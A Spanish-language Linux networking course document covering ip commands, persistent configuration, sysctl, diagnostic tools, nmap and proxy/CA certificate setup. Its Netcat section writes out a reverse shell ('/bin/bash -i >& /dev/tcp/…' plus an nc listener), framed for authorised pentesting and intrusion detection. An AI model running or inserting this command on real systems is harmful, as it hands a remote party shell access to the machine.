# Configuración de red

## Índice

1. [Configuración de red de forma no persistente](#1-configuración-de-red-de-forma-no-persistente)
   1. [Gestión de parámetros de enlace](#11-gestión-de-parámetros-de-enlace)
   2. [Gestión de tabla ARP (capa de enlace)](#12-gestión-de-tabla-arp-capa-de-enlace)
   3. [Gestión de direcciones IP (capa de red)](#13-gestión-de-direcciones-ip-capa-de-red)
   4. [Configuración de rutas (capa de red)](#14-configuración-de-rutas-capa-de-red)
   5. [Fichero `/etc/hosts`](#15-fichero-etchosts)
2. [Configuración de red de forma persistente](#2-configuración-de-red-de-forma-persistente)
   1. [Uso de `/etc/network/interfaces` (sistema Debian)](#21-uso-de-etcnetworkinterfaces-sistema-debian)
   2. [Netplan (Ubuntu > 20.04)](#22-netplan-ubuntu--2004)
3. [Otros parámetros relevantes de la red](#3-otros-parámetros-relevantes-de-la-red)
   1. [Reenvío IP](#31-reenvío-ip)
   2. [Desactivar la respuesta de paquetes ICMP](#32-desactivar-la-respuesta-de-paquetes-icmp)
4. [Herramientas de utilidad de red](#4-herramientas-de-utilidad-de-red)
   1. [ping](#41-ping)
   2. [ss](#42-ss)
   3. [traceroute y tracepath](#43-traceroute-y-tracepath)
   4. [Netcat](#44-netcat)
   5. [nmcli](#45-nmcli)
   6. [hostnamectl](#46-hostnamectl)
   7. [Configurar el cliente de DNS](#47-configurar-el-cliente-de-dns)
   8. [Comando dig](#48-comando-dig)
   9. [Comando host](#49-comando-host)
   10. [Comando getent](#410-comando-getent)
   11. [Comando nmap](#411-comando-nmap)
5. [Configuración de proxy en Debian](#5-configuración-de-proxy-en-debian)
   1. [Variables de entorno del proxy](#51-variables-de-entorno-del-proxy)
   2. [Certificados del proxy y el error `SEC_ERROR_UNKNOWN_ISSUER`](#52-certificados-del-proxy-y-el-error-sec_error_unknown_issuer)

---

## 1. Configuración de red de forma no persistente

Hasta la primera década del siglo XXI, los comandos `ifconfig` y `route` se utilizaban para realizar configuraciones de red. En **GNU/Linux** (Debian/Ubuntu), estas utilidades se distribuían dentro del paquete `net-tools`, el cual fue declarado obsoleto en 2011. Actualmente, se recomienda la migración al estándar **iproute2**. 

Todas las utilidades de configuración incluidas en `net-tools` se han unificado en **iproute2** bajo el comando `ip`.

> **Nota:** Al usar el comando `ip`, no es necesario escribir completamente sus argumentos. Solo hace falta escribir la parte mínima para desambiguar. Por ejemplo, `ip address show` se puede resumir en `ip a s`. Si el último parámetro es `show`, se puede omitir (ej. `ip a`).

### 1.1 Gestión de parámetros de enlace

La gestión de parámetros de la capa de enlace se hace con el comando `ip link`. Esto permite consultar los parámetros de enlace, cambiar el estado (`up`/`down`), el nombre de la interfaz, el MTU o la dirección MAC.

| Comando `ip link` | Definición |
|-------------------|------------|
| `ip link show` | Permite ver los datos de la interfaz relativos a la capa de enlace. |
| `ip link set enp0s8 down` | Desactiva la interfaz especificada (usar `up` para activarla). |
| `ip link set enp0s8 name eth2` | Renombra la interfaz `enp0s8` a `eth2`. No se permite cambiar si la interfaz está activa. |
| `ip link set enp0s8 address 02:01...` | Cambia la dirección MAC. La interfaz debe estar apagada. |
| `ip link set enp0s8 mtu 1200` | Cambia el MTU (tamaño máximo de trama). Por defecto en Ethernet es 1500. |
| `ip link set enp0s8 multicast off`| Desactiva el tráfico multicast. (Usar `on` para activar). |
| `ip link set enp0s8 txqueuelen 2000`| Establece el tamaño de la cola de envío de tramas a 2000. |
| `ip link set dev enp0s8 promisc on`| Activa el modo promiscuo para interceptar todo el tráfico que llegue al adaptador de red. |

### 1.2 Gestión de tabla ARP (capa de enlace)

El protocolo **ARP (Address Resolution Protocol)** permite obtener direcciones MAC de otros equipos del mismo segmento de red dada su dirección IP. Se emplea una caché llamada **tabla ARP** para almacenar asociaciones de IP-MAC temporalmente.

El manejo de la tabla ARP se realiza con el comando `ip neighbour`.

| Comando `ip neighbour` | Definición |
|------------------------|------------|
| `ip neighbour show` | Muestra la tabla de ARP (vecinos) del equipo. |
| `ip neighbour flush dev enp0s8` | Borra todas las entradas ARP asociadas a la interfaz `enp0s8`. |
| `ip neighbour del lladdr MAC to IP dev...`| Borra una entrada ARP específica (MAC e IP). |
| `ip neighbour add IP lladdr MAC dev...` | Añade manualmente una entrada ARP permanente a la tabla. |

### 1.3 Gestión de direcciones IP (capa de red)

La gestión se hace con `ip address`. Cada dispositivo debe tener al menos una dirección de red. 

| Comando `ip address` | Definición |
|----------------------|------------|
| `ip address show dev enp0s8` | Muestra las direcciones IP de `enp0s8`. |
| `ip address flush dev enp0s8` | Elimina todas las direcciones IP de la interfaz. |
| `ip address add IP/MASCARA dev enp0s8` | Añade una dirección IP a la interfaz especificada. |
| `ip address del IP/MASCARA dev enp0s8` | Elimina una dirección IP de la interfaz. |

> **Nota:** Al configurar una dirección IP, Linux añade automáticamente la ruta directa hacia la red asociada a esa IP.

### 1.4 Configuración de rutas (capa de red)

La gestión de rutas (estáticas) se hace con el comando `ip route`.

| Comando `ip route` | Definición |
|--------------------|------------|
| `ip route show` | Muestra la tabla de enrutamiento actual. |
| `ip route add RED/MASCARA dev enp0s8` | Añade una ruta directa hacia la red a través del dispositivo especificado. |
| `ip route del RED/MASCARA` | Borra la entrada correspondiente de la tabla de rutas. |
| `ip route add RED/MASCARA via IP_GW` | Añade una ruta que pasa a través de una puerta de enlace (`gateway`). |
| `ip route add default via IP_GW` | Añade la ruta por defecto (`default gateway`). |
| `ip route del default` | Borra la ruta por defecto. |

### 1.5 Fichero `/etc/hosts`

El fichero `/etc/hosts` es un archivo de texto plano que asocia nombres legibles con direcciones IP. Funciona como un solucionador DNS local y se consulta antes de enviar peticiones a servidores DNS externos.

```bash
# Ejemplo de /etc/hosts
127.0.0.1       localhost
127.0.1.1       usuario

# Servidores
192.168.1.10    servidor.local
```

---

## 2. Configuración de red de forma persistente

Para hacer permanente la configuración, se puede usar:
- **NetworkManager**: Usado mayormente en distribuciones de escritorio.
- **Netplan** (`/etc/netplan/*`): Introducido en Ubuntu 20.04.
- **ifupdown/interfaces** (`/etc/network/interfaces`): Tradicional en Debian y servidores clásicos.

### 2.1 Uso de `/etc/network/interfaces` (sistema Debian)

```bash
# Configuración DHCP (IPv4 e IPv6)
auto enp0s8
allow-hotplug enp0s8
iface enp0s8 inet dhcp
iface enp0s8 inet6 dhcp

# Configuración estática (IPv4)
auto enp0s8
allow-hotplug enp0s8
iface enp0s8 inet static
    address 192.168.2.7
    netmask 255.255.255.0
    gateway 192.168.2.1
    dns-nameservers 8.8.8.8 1.1.1.1
```

> **Nota:** La directiva `auto` hace que la interfaz se levante durante el arranque del sistema, mientras que `allow-hotplug` la levanta cuando el núcleo detecta que se conecta el dispositivo. En un servidor con la tarjeta siempre presente basta con `auto`; ambas pueden convivir sin problema.

> **Nota:** El fichero principal es `/etc/network/interfaces`, pero conviene fijarse en que suele terminar con la línea `source /etc/network/interfaces.d/*`. Gracias a ella se puede añadir cada interfaz en un fichero separado dentro del directorio `interfaces.d/`, lo que resulta más ordenado que acumularlo todo en un único archivo.

> **Nota:** Tras editar la configuración, los cambios no se aplican solos. Hay que reiniciar el servicio con `systemctl restart networking`, o levantar y bajar la interfaz concreta con `ifup enp0s8` e `ifdown enp0s8`.

> **Aviso:** Los servidores DNS también se declaran aquí, con la directiva `dns-nameservers` (como en el ejemplo estático). Para que esa línea surta efecto y actualice `/etc/resolv.conf` debe estar instalado el paquete `resolvconf`; si no lo está, los servidores DNS se fijan a mano en `/etc/resolv.conf`, tal como se explica en el apartado «Configurar el cliente de DNS».

> **Advertencia:** En un sistema donde `NetworkManager` gestione la red, no deben mezclarse ambos métodos: una interfaz declarada en `/etc/network/interfaces` queda fuera del control de `NetworkManager`, y configurar la misma tarjeta por los dos sitios provoca conflictos. Conviene decidir un único gestor de red por máquina.

### 2.2 Netplan (Ubuntu > 20.04)

Netplan utiliza YAML para configurar la red y reside en `/etc/netplan/`.

```yaml
# Ejemplo: /etc/netplan/01-netcfg.yaml
network:
  version: 2
  ethernets:
    enp0s3:
      dhcp4: true
    enp0s8:
      dhcp4: no
      addresses:
        - 192.168.121.221/24
      routes:
        - to: default
          via: 192.168.121.1
      nameservers:
        addresses:
          - 8.8.8.8
          - 1.1.1.1
```

Para validar y aplicar los cambios:

```bash
sudo netplan try
sudo netplan apply
```

---

## 3. Otros parámetros relevantes de la red

### 3.1 Reenvío IP

Por defecto, Linux funciona como `workstation` (descarta paquetes si la IP destino no es la suya). Para que actúe como router, se debe activar el **Reenvío IP** (`IP Forwarding`).

Se puede activar de forma temporal de tres maneras equivalentes, ya que `sysctl` no es más que una interfaz cómoda sobre los ficheros de `/proc/sys/`:

```bash
root@debian:~# sysctl -w net.ipv4.ip_forward=1
root@debian:~# echo 1 > /proc/sys/net/ipv4/ip_forward
```

> **Importante:** Cualquiera de las dos órdenes surte efecto al instante pero **se pierde al reiniciar**. Para que el cambio sea permanente hay que escribirlo en `/etc/sysctl.conf`, o mejor en un fichero propio dentro de `/etc/sysctl.d/`, y recargarlo con `sysctl -p`:
>
> ```bash
> root@debian:~# echo 'net.ipv4.ip_forward = 1' > /etc/sysctl.d/99-router.conf
> root@debian:~# sysctl -p /etc/sysctl.d/99-router.conf
> net.ipv4.ip_forward = 1
> ```

> **Nota:** Activar el reenvío convierte el equipo en un router, pero no decide **qué** tráfico puede pasar ni con qué direcciones sale. Eso lo hace el cortafuegos con la cadena `FORWARD` y la traducción de direcciones (SNAT y DNAT), que se explican en el documento 46 junto con un cortafuegos perimetral completo.

### 3.2 Desactivar la respuesta de paquetes ICMP

Para evitar que el servidor responda a peticiones PING (`echo request`), se ajusta el parámetro `icmp_echo_ignore_all`, de forma temporal con `sysctl -w` o persistente en `/etc/sysctl.conf`:

```bash
# Temporal, hasta el próximo reinicio
root@debian:~# sysctl -w net.ipv4.icmp_echo_ignore_all=1

# Persistente, añadido a /etc/sysctl.conf
net.ipv4.icmp_echo_ignore_all = 1
```

> **Advertencia:** El bloque de configuración persistente debe contener **únicamente** los parámetros que se desean cambiar. Mezclar aquí `net.ipv4.ip_forward = 1`, como es fácil hacer copiando del apartado anterior, convertiría el equipo en un router de forma permanente sin pretenderlo. Cada directiva de `sysctl` es independiente y no guarda relación con las demás.

> **Nota:** Dejar de responder al PING no oculta la máquina en la red: un escaneo de puertos con `nmap` la seguirá detectando en cuanto encuentre un puerto abierto. Es una medida de ruido de fondo, no de seguridad real.

---

## 4. Herramientas de utilidad de red

### 4.1 ping

Verifica conectividad ICMP con otro host.

```bash
# -c: Número de ecos a emitir
# -I: Interfaz específica
# -b: Envío a IP de broadcast
ping -c 1 10.9.238.170
ping -I eth0 192.168.1.60
```

### 4.2 ss

`ss` (*socket statistics*) muestra los sockets abiertos del sistema: qué puertos están en escucha y qué conexiones hay establecidas. Sustituye al antiguo `netstat` del paquete `net-tools`, igual que `ip` sustituyó a `ifconfig`.

| Comando | Descripción |
|---|---|
| `ss -tuln` | Lista los puertos TCP (`-t`) y UDP (`-u`) en escucha (`-l`), sin resolver nombres (`-n`). |
| `ss -tulnp` | Igual, añadiendo el proceso (`-p`) que abre cada puerto (requiere `root`). |
| `ss -t state established` | Muestra solo las conexiones TCP ya establecidas. |
| `ss -s` | Imprime un resumen con el número de sockets por protocolo y estado. |

```bash
root@debian:~# ss -tulnp
Netid  State   Recv-Q  Send-Q  Local Address:Port  Peer Address:Port  Process
tcp    LISTEN  0       128     0.0.0.0:22          0.0.0.0:*          users:(("sshd",pid=612,fd=3))
tcp    LISTEN  0       244     127.0.0.1:5432      0.0.0.0:*          users:(("postgres",pid=811,fd=6))
```

> **Nota:** La equivalencia con el viejo `netstat` es directa: `ss -tulnp` hace lo mismo que `netstat -tulnp`. Conviene acostumbrarse a `ss`, porque `netstat` ya no viene instalado por defecto en Debian ni Ubuntu recientes. En la salida, una dirección local `0.0.0.0` indica que el servicio escucha en **todas** las interfaces, mientras que `127.0.0.1` significa que solo acepta conexiones desde la propia máquina.

### 4.3 traceroute y tracepath

Mientras que `ping` solo dice si el destino responde, `traceroute` muestra **el camino** que siguen los paquetes salto a salto (cada router intermedio) con el tiempo de respuesta de cada uno. Es la herramienta para localizar en qué punto de la red se pierde o se ralentiza el tráfico.

```bash
usuario@debian:~$ traceroute www.debian.org
 1  _gateway (192.168.1.1)   0.512 ms   0.480 ms   0.470 ms
 2  10.0.0.1 (10.0.0.1)      8.933 ms   9.021 ms   8.870 ms
 3  * * *
 4  ae-1.router.isp.net ...  12.4 ms   12.1 ms   12.6 ms
```

> **Nota:** `traceroute` no viene instalado por defecto (`apt install traceroute`). Como alternativa, `tracepath` ofrece una función parecida, no necesita privilegios de `root` y suele estar ya presente. Los saltos que aparecen como `* * *` son routers que no responden a este tipo de sondeo, algo normal que no implica un fallo de la conexión.

### 4.4 Netcat

`nc` es la "navaja suiza" de las redes. Permite abrir puertos, crear clientes TCP/UDP y comprobar si un puerto remoto está abierto.

> **Advertencia:** Existen varias implementaciones de `netcat` con sintaxis incompatibles. La que trae Debian por defecto es la de **OpenBSD** (`netcat-openbsd`), en la que la opción `-p` **no** se usa junto a `-l`: el puerto de escucha se indica directamente como argumento. Así, `nc -l -p 8080` es la sintaxis de la versión *traditional* y en OpenBSD se escribe `nc -l 8080`. Para saber cuál hay instalada, `readlink -f $(which nc)`.

| Comando (OpenBSD) | Descripción |
|---|---|
| `nc -l 8080` | Pone la máquina a escuchar en el puerto TCP 8080. |
| `nc -zv localhost 22` | Comprueba si el puerto 22 está abierto sin enviar datos (`-z`). |
| `nc -zv 192.168.1.10 20-25` | Comprueba un rango de puertos. |
| `nc -u ...` | Emplea UDP en lugar de TCP. |

**Ejemplo de chat simple:**

```bash
# Servidor (OpenBSD netcat)
nc -l 2000

# Cliente
nc 192.168.112.1 2000
```

También sirve para transferir un fichero entre dos máquinas sin necesidad de un servicio dedicado:

```bash
# Receptor
nc -l 2000 > copia.tar.gz

# Emisor
nc 192.168.112.1 2000 < original.tar.gz
```

> **Nota (contexto de seguridad):** En auditorías y ejercicios de *pentesting* autorizados, `netcat` se emplea para establecer una *reverse shell*: la máquina comprometida inicia la conexión **hacia** el analista, en lugar de esperar a que este se conecte. Esta dirección de conexión es la habitual porque suele sortear los cortafuegos, que filtran el tráfico entrante pero no el saliente.

```bash
# 1. El equipo del analista escucha en el puerto 1331
nc -lvnp 1331

# 2. El equipo remoto abre una shell hacia el analista
/bin/bash -i >& /dev/tcp/198.51.100.250/1331 0>&1
```

> **Advertencia:** El segundo comando **no usa `netcat`**: aprovecha el fichero virtual `/dev/tcp/host/puerto`, una función propia de Bash tratada en el documento 10, que abre una conexión de red al leer o escribir en él. Por eso funciona incluso en sistemas donde `netcat` no está instalado. Comprender este mecanismo es tan útil para el que defiende una red como para el que la audita: detectar una conexión saliente inesperada hacia un puerto poco habitual es una de las señales de compromiso más claras.

### 4.5 nmcli

Herramienta de línea de órdenes para gestionar **NetworkManager**, el gestor de red por defecto en los escritorios de Debian y Ubuntu. Permite consultar el estado de la red y crear o modificar conexiones de forma persistente, sin editar ficheros a mano.

| Comando | Descripción |
|---|---|
| `nmcli device status` | Muestra las interfaces y su estado (conectada, sin gestionar...). |
| `nmcli connection show` | Lista los perfiles de conexión definidos. |
| `nmcli connection up NOMBRE` | Activa un perfil de conexión (usar `down` para desactivarlo). |
| `nmcli device wifi list` | Muestra las redes WiFi al alcance. |
| `nmcli device wifi connect SSID password CLAVE` | Se conecta a una red WiFi. |

Ejemplo de creación de una conexión con IP estática, persistente de inmediato:

```bash
root@debian:~# nmcli connection add type ethernet ifname enp0s8 con-name lan-fija \
    ip4 192.168.2.7/24 gw4 192.168.2.1
root@debian:~# nmcli connection modify lan-fija ipv4.dns "8.8.8.8 1.1.1.1"
root@debian:~# nmcli connection up lan-fija
```

> **Nota:** Existe además `nmtui`, una interfaz de texto interactiva basada en menús para quien prefiera no memorizar la sintaxis de `nmcli`. Ambas actúan sobre NetworkManager, de modo que no deben combinarse con la edición manual de `/etc/network/interfaces` sobre la misma interfaz (ver la advertencia del apartado 2.1).

### 4.6 hostnamectl

Muestra y permite configurar el nombre del equipo, administrado por `systemd`.

```bash
root@debian:~# hostnamectl set-hostname servidor.curso.local
root@debian:~# hostnamectl
 Static hostname: servidor.curso.local
       Icon name: computer-vm
         Chassis: vm
```

> **Nota:** `hostnamectl set-hostname` aplica el cambio de inmediato y lo hace persistente escribiéndolo en `/etc/hostname`; no hace falta reiniciar ningún servicio. El *prompt* de la terminal actual, en cambio, no se actualiza hasta abrir una sesión nueva, porque se calculó al iniciarla.

> **Importante:** La orden clásica **`hostname`** también cambia el nombre, pero **solo hasta el siguiente reinicio**: cambia el nombre que tiene el núcleo en memoria, pero no escribe nada en `/etc/hostname`. `hostnamectl` lo deja claro, porque distingue entre el nombre **transitorio** (*transient*), el que está en uso ahora, y el **estático** (*static*), el guardado en `/etc/hostname` que se cargará en el próximo arranque:
>
> ```bash
> usuario@servidor:~$ sudo hostname cliente
> usuario@servidor:~$ hostnamectl
> Transient hostname: cliente
>    Static hostname: servidor
>          Icon name: computer-vm
> ```
>
> Al reiniciar, el equipo volvería a llamarse `servidor`. Para que el cambio sea persistente hay que usar `hostnamectl set-hostname`, que cambia los dos a la vez, y actualizar `/etc/hosts`:
>
> ```bash
> usuario@servidor:~$ sudo hostnamectl set-hostname cliente
> usuario@servidor:~$ sudo sed -i 's/^127\.0\.1\.1\s.*/127.0.1.1\tcliente/' /etc/hosts
> usuario@servidor:~$ cat /etc/hostname
> cliente
> ```
>
> Tras `set-hostname`, `hostnamectl` ya no muestra la línea `Transient hostname`, porque los dos nombres vuelven a coincidir. En ambos casos el *prompt* sigue mostrando `servidor` hasta que se abre una sesión nueva.

> **Recuerda:** Cambiar el *hostname* no basta para que la máquina se reconozca a sí misma por ese nombre. Conviene añadir también la línea correspondiente en `/etc/hosts` asociándolo a `127.0.1.1`, tal como hace el instalador de Debian. De lo contrario, algunos programas tardan en arrancar mientras intentan resolver sin éxito el nombre del propio equipo.

### 4.7 Configurar el cliente de DNS

Edición manual de `/etc/resolv.conf`:

```bash
nameserver 8.8.8.8
nameserver 8.8.4.4
domain curso.local
search localdomain curso.local
```

> **Advertencia:** En la mayoría de sistemas actuales, `/etc/resolv.conf` **lo genera automáticamente** otro servicio (`NetworkManager`, `systemd-resolved` o `resolvconf`), de modo que cualquier cambio escrito a mano se **pierde** en la siguiente renovación de DHCP o reinicio de la red. Una pista de que es así es que el propio fichero suele empezar con un comentario de aviso, o ser un enlace simbólico:
>
> ```bash
> usuario@debian:~$ ls -l /etc/resolv.conf
> lrwxrwxrwx 1 root root 39 sep 18 08:12 /etc/resolv.conf -> ../run/systemd/resolve/stub-resolv.conf
> ```
>
> En ese caso, los servidores DNS se configuran en el gestor correspondiente: con la directiva `dns-nameservers` en `/etc/network/interfaces`, en la sección `nameservers` de Netplan, o mediante `nmcli`.

### 4.8 Comando dig

Consulta avanzada a servidores DNS para extraer registros (A, MX, TXT, etc.).

```bash
dig a +short www.aibench.org
```

### 4.9 Comando host

Alternativa simplificada a `dig` para resolución DNS rápida.

```bash
host tele2.es
```

### 4.10 Comando getent

Consulta bases de datos del sistema controladas por NSS (Name Service Switch) en `/etc/nsswitch.conf`. 

```bash
getent passwd operador   # Extrae la línea de /etc/passwd
getent group             # Extrae los grupos
getent hosts google.com  # Resuelve el nombre usando el mismo camino que las aplicaciones
```

> **Importante:** El valor de `getent hosts` frente a `dig` o `host` es que sigue **exactamente el mismo camino de resolución que usan las aplicaciones normales**, definido en `/etc/nsswitch.conf`. Eso incluye `/etc/hosts`, el DNS y cualquier otra fuente configurada, en el orden establecido. Por eso, si un programa resuelve un nombre de forma distinta a lo que devuelve `dig`, la respuesta suele estar en `getent`: probablemente exista una entrada en `/etc/hosts` que `dig`, que consulta el DNS directamente, no llega a ver.

### 4.11 Comando nmap

Herramienta avanzada de escaneo de puertos, detección de versiones y OS.

```bash
apt install nmap -y
nmap -v -A 192.168.1.125
```

> **Nota:** La opción `-A` activa detección de SO, versiones de servicios, scripts de reconocimiento (NSE) y traceroute. La opción `-v` aumenta la verbosidad de salida.

> **Advertencia:** `nmap` solo debe usarse contra equipos y redes **propios o con autorización expresa**. Escanear sistemas de terceros sin permiso puede ser constitutivo de delito, además de disparar las alarmas de sus sistemas de detección de intrusiones. En este curso se emplea siempre dentro del laboratorio virtual.

---

## 5. Configuración de proxy en Debian

### 5.1 Variables de entorno del proxy

Para configurar un proxy global en el sistema se pueden declarar variables de entorno en un archivo dedicado, como `/etc/profile.d/proxy.sh`.

```bash
# http/https
export http_proxy="http://xx.xx.xx.xx:yyyy/"
export https_proxy="http://xx.xx.xx.xx:yyyy/"

# curl
export HTTP_PROXY="http://xx.xx.xx.xx:yyyy/"
export HTTPS_PROXY="http://xx.xx.xx.xx:yyyy/"
```

Luego se aplican las variables con `source`:

```bash
source /etc/profile.d/proxy.sh
```

> **Nota:** Para que las aplicaciones ejecutadas con `sudo` conserven estas variables, se debe añadir al archivo `/etc/sudoers`:
> ```bash
> Defaults        env_keep += "http_proxy https_proxy HTTP_PROXY HTTPS_PROXY"
> ```

> **Nota:** Es habitual declarar también la variable `no_proxy` con las direcciones que deben quedar **fuera** del proxy (el bucle local y la red interna), para no encaminar por él el tráfico local:
>
> ```bash
> export no_proxy="localhost,127.0.0.1,192.168.0.0/16"
> ```

> **Importante:** El gestor de paquetes `apt` **no** siempre usa estas variables de entorno, sobre todo al ejecutarse desde servicios del sistema. Para que descargue a través del proxy, lo más fiable es configurarlo en su propio fichero:
>
> ```bash
> # /etc/apt/apt.conf.d/95proxy
> Acquire::http::Proxy  "http://xx.xx.xx.xx:yyyy/";
> Acquire::https::Proxy "http://xx.xx.xx.xx:yyyy/";
> ```

### 5.2 Certificados del proxy y el error `SEC_ERROR_UNKNOWN_ISSUER`

Cuando el proxy del aula (o el antivirus del equipo anfitrión) inspecciona el tráfico **HTTPS**, es muy habitual que en la máquina virtual el navegador bloquee las páginas con el error **`SEC_ERROR_UNKNOWN_ISSUER`** («emisor desconocido»). No es un virus ni un fallo: es la seguridad de HTTPS funcionando. En este apartado se explica por qué ocurre y cómo resolverlo instalando el certificado del proxy.

**Qué es un certificado y por qué aparece el error**

Cuando una web usa `https://`, pasan dos cosas: el tráfico va **cifrado** (nadie que escuche la red lo puede leer) y el servidor se **autentica** (demuestra que es quien dice ser). Para autenticarse, el servidor enseña su **certificado digital**, que es como su DNI. Nos fiamos de ese «DNI» porque lo ha firmado una **Autoridad de Certificación (CA)** de confianza (DigiCert, Let's Encrypt, GlobalSign...), igual que nos fiamos de un DNI porque lo emite el Estado y no está impreso en casa. El navegador trae de fábrica una lista de CA en las que confía.

Un proxy que inspecciona HTTPS actúa como un intermediario (*man-in-the-middle* legítimo):

1. El proxy abre la conexión real con la web (por ejemplo `www.google.com`) y comprueba que es segura.
2. Como el proxy no tiene la clave privada de Google, **fabrica al vuelo un certificado** para `www.google.com` y lo firma con **su propia CA** (la CA raíz del centro o del antivirus).
3. El equipo anfitrión (Windows) **ya tiene instalada esa CA** en su lista de confianza, así que navega sin avisos.
4. La máquina virtual Linux es un sistema recién instalado: **no conoce la CA del proxy**. Al ver que el certificado de Google está firmado por un emisor desconocido, el navegador bloquea la página. De ahí el error.

La solución es **decirle a la máquina virtual que confíe en la CA del proxy**, instalando su certificado.

> **Advertencia:** Instalar una CA hace que el sistema confíe en **todos** los certificados que esa CA firme. Hazlo solo con la CA del proxy de tu organización, que es de confianza. Nunca instales una CA de origen desconocido: quien controle su clave privada podría descifrar e impersonar cualquier web que visites.

**Clave pública y clave privada: dos tipos de certificado distintos**

Es importante no confundir dos cosas que el navegador trata por separado, porque es el origen de un error típico al importar:

| Tipo | ¿Incluye clave privada? | Para qué sirve | Dónde se instala |
|---|:-:|---|---|
| Certificado de **Autoridad (CA)** | No, solo la parte pública | Confiar en los certificados que esa CA firma (verificar webs) | Almacén de **Autoridades** |
| Certificado **personal** | Sí (obligatorio) | Identificarte tú (firmar documentos, trámites con la FNMT o el DNIe) | **Tus** certificados |

El certificado del proxy es una **CA**: solo lleva la parte pública, porque solo sirve para *verificar*, no para *identificarnos*. Si se intenta importar en la sección de certificados personales, el navegador lo rechaza con un mensaje del tipo «no posee la clave privada correspondiente», porque un certificado personal exige demostrar la propiedad con una clave privada secreta. Por eso hay que importarlo en **Autoridades**.

**Paso 1: obtener el certificado de la CA del proxy**

Desde el propio navegador de la máquina virtual (Firefox), en la página del error:

1. Pulsa **Avanzado → Ver el certificado del sitio**.
2. Arriba se muestra la cadena de certificados. Selecciona el de **más a la derecha**: es la CA raíz, es decir, el emisor (el nombre del firewall del centro o del antivirus).
3. En la sección **Varios**, descarga el fichero con **PEM (cert)**.

> **Nota:** PEM es un formato de texto para certificados (empieza por `-----BEGIN CERTIFICATE-----`). Un fichero `.pem` o `.crt` de una CA contiene **solo la clave pública**, así que se puede compartir sin riesgo. Lo que nunca se comparte es la clave privada.

**Paso 2: confiar en la CA dentro de Firefox**

Firefox tiene su **propio** almacén de certificados, independiente del sistema:

1. Menú **≡ → Ajustes → Privacidad y seguridad**.
2. En la sección **Certificados**, pulsa **Ver certificados...**.
3. Ve a la pestaña **Autoridades** (no a «Sus certificados»).
4. **Importar...** y elige el fichero descargado.
5. Marca **«Confiar en esta CA para identificar sitios web»** y acepta.

Tras esto, Firefox deja de mostrar el error, porque ya reconoce al emisor.

**Paso 3 (recomendado): instalar la CA en todo el sistema Linux**

El almacén de Firefox no lo usan ni la terminal ni otros programas. Si quieres que también funcionen `apt`, `curl`, `wget`, `git` y navegadores como Chromium, hay que instalar la CA en el **almacén del sistema**. En Debian/Ubuntu, los certificados de CA locales van en `/usr/local/share/ca-certificates/` y **deben tener extensión `.crt`**:

```bash
usuario@debian:~$ sudo cp ca-aula.pem /usr/local/share/ca-certificates/ca-aula.crt
usuario@debian:~$ sudo update-ca-certificates
Updating certificates in /etc/ssl/certs...
1 added, 0 removed; done.
```

`update-ca-certificates` lee los ficheros de ese directorio y regenera el paquete de confianza del sistema (`/etc/ssl/certs/ca-certificates.crt`). A partir de ahí, las herramientas de línea de comandos confían en la CA del proxy.

> **Importante:** El fichero **tiene que acabar en `.crt`**, aunque el contenido sea PEM. `update-ca-certificates` ignora los `.pem` de ese directorio. El contenido no cambia: solo se renombra la extensión al copiarlo, como en el ejemplo.

> **Nota:** Para que Firefox confíe directamente en las CA del sistema (y ahorrarte el paso 2), escribe `about:config` en la barra de direcciones y pon **`security.enterprise_roots.enabled`** en **`true`**. Con eso, Firefox lee también el almacén de Linux.

**Resumen**

- El error `SEC_ERROR_UNKNOWN_ISSUER` aparece porque la VM no conoce la CA del proxy que inspecciona el HTTPS; en Windows no sale porque esa CA ya está instalada.
- Se arregla instalando el **certificado público** de esa CA: en **Autoridades** de Firefox (paso 2) y/o en el **almacén del sistema** con `update-ca-certificates` (paso 3).
- Para **verificar** webs y CA basta la clave **pública**; la clave **privada** solo hace falta cuando el que se identifica eres tú (certificados personales).
